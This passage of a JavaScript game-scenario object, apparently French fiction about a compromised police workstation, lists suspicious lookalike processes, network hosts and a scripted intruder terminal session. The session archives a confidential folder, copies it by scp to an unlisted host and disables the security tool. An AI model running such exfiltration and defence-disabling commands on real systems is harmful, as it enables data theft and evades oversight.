      { n: "explorer.exe", pub: "GPD-OS", cpu: 1, net: "—" },
      { n: "svchost.exe", pub: "GPD-OS", cpu: 2, net: "10.12.0.1" },
      { n: "svch0st.exe", pub: "Inconnu", cpu: 38, net: "10.66.6.13", bad: true },
      { n: "chat-secure.exe", pub: "GPD-OS", cpu: 1, net: "10.12.0.8" },
      { n: "gpd-update.exe", pub: "Inconnu", cpu: 21, net: "10.66.6.13", bad: true },
      { n: "audiodg.exe", pub: "GPD-OS", cpu: 0, net: "—" },
      { n: "fci-client.exe", pub: "Police de Golza · DSI", cpu: 2, net: "10.12.0.20" },
      { n: "rdpclip.exe", pub: "Inconnu", cpu: 12, net: "10.66.6.13", bad: true },
      { n: "spoolsv.exe", pub: "GPD-OS", cpu: 0, net: "—" },
    ],
    hosts: [
      { ip: "10.12.0.1", n: "Passerelle du commissariat" },
      { ip: "10.12.0.20", n: "Serveur du fichier central" },
      { ip: "10.66.6.13", n: "Hôte non référencé" },
      { ip: "185.31.4.2", n: "Serveur de mises à jour GPD-OS" },
    ],
    stream: [
      "fallen@gpd-4471:~$ whoami",
      "aaron.selina",
      "fallen@gpd-4471:~$ ls CONFIDENTIAL/",
      "PROJECT_CHIMERE  BACKUP  PROFILES",
      "fallen@gpd-4471:~$ tar -czf /tmp/.x CONFIDENTIAL/",
      "fallen@gpd-4471:~$ scp /tmp/.x 10.66.6.13:/drop/",
      "  envoi : ███░░░░░░░",
      "fallen@gpd-4471:~$ sentinelle --disable",
      "Protection désactivée.",
      "fallen@gpd-4471:~$ echo \"Bonsoir, Aaron.\"",
    ],
  },
});
